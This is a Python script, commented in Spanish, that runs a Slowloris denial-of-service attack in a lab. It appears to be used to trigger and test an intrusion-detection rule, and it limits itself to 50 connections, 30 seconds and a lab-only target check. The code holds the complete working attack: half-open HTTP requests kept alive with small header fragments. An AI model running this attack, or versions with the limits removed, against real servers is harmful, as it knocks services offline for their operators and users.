#!/usr/bin/env python3
"""Slowloris (R4/R5, firma "LOCAL Slowloris (fragmentos de cabecera repetidos)", sid 9000066): muchas conexiones
TCP completas que nunca terminan el request HTTP; cada una manda, de forma repetida, un fragmento de cabecera muy
pequeno (menos de 40 bytes), para mantener la conexion ocupada sin agotar el ancho de banda.

Tope duro en este script (no viene de _comun.py, que esta pensado para rafagas de paquetes, no para conexiones
sostenidas): maximo 50 conexiones y 30 s de duracion total, aunque se pida mas por linea de comandos.

    python3 slowloris.py --destino 10.0.0.40 --puerto 8001 --conexiones 25 --duracion 20
"""
import argparse
import socket
import time

from _comun import validar_lab

MAX_CONEXIONES = 50
MAX_DURACION_SEC = 30


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--destino", default="10.0.0.40")
    ap.add_argument("--puerto", type=int, default=8001)
    ap.add_argument("--conexiones", type=int, default=25)
    ap.add_argument("--duracion", type=int, default=20, help="segundos que se mantienen las conexiones abiertas")
    ap.add_argument("--dry-run", action="store_true")
    a = ap.parse_args()

    validar_lab(a.destino)
    conexiones = min(a.conexiones, MAX_CONEXIONES)
    duracion = min(a.duracion, MAX_DURACION_SEC)
    print(f"Slowloris -> {a.destino}:{a.puerto}: {conexiones} conexiones durante {duracion} s. Regla esperada: sid 9000066.")
    if a.dry_run:
        return

    socks = []
    for i in range(conexiones):
        try:
            s = socket.create_connection((a.destino, a.puerto), timeout=2)
            s.send(f"GET /?{i} HTTP/1.1\r\nHost: {a.destino}\r\n".encode())
            socks.append(s)
        except OSError:
            pass

    fin = time.time() + duracion
    while time.time() < fin and socks:
        for s in list(socks):
            try:
                s.send(f"X-a-{int(time.time())}: 1\r\n".encode())    # fragmento chico, nunca cierra la cabecera (sin \r\n\r\n)
            except OSError:
                socks.remove(s)
        time.sleep(3)

    for s in socks:
        try:
            s.close()
        except OSError:
            pass
    print("listo.")


if __name__ == "__main__":
    main()
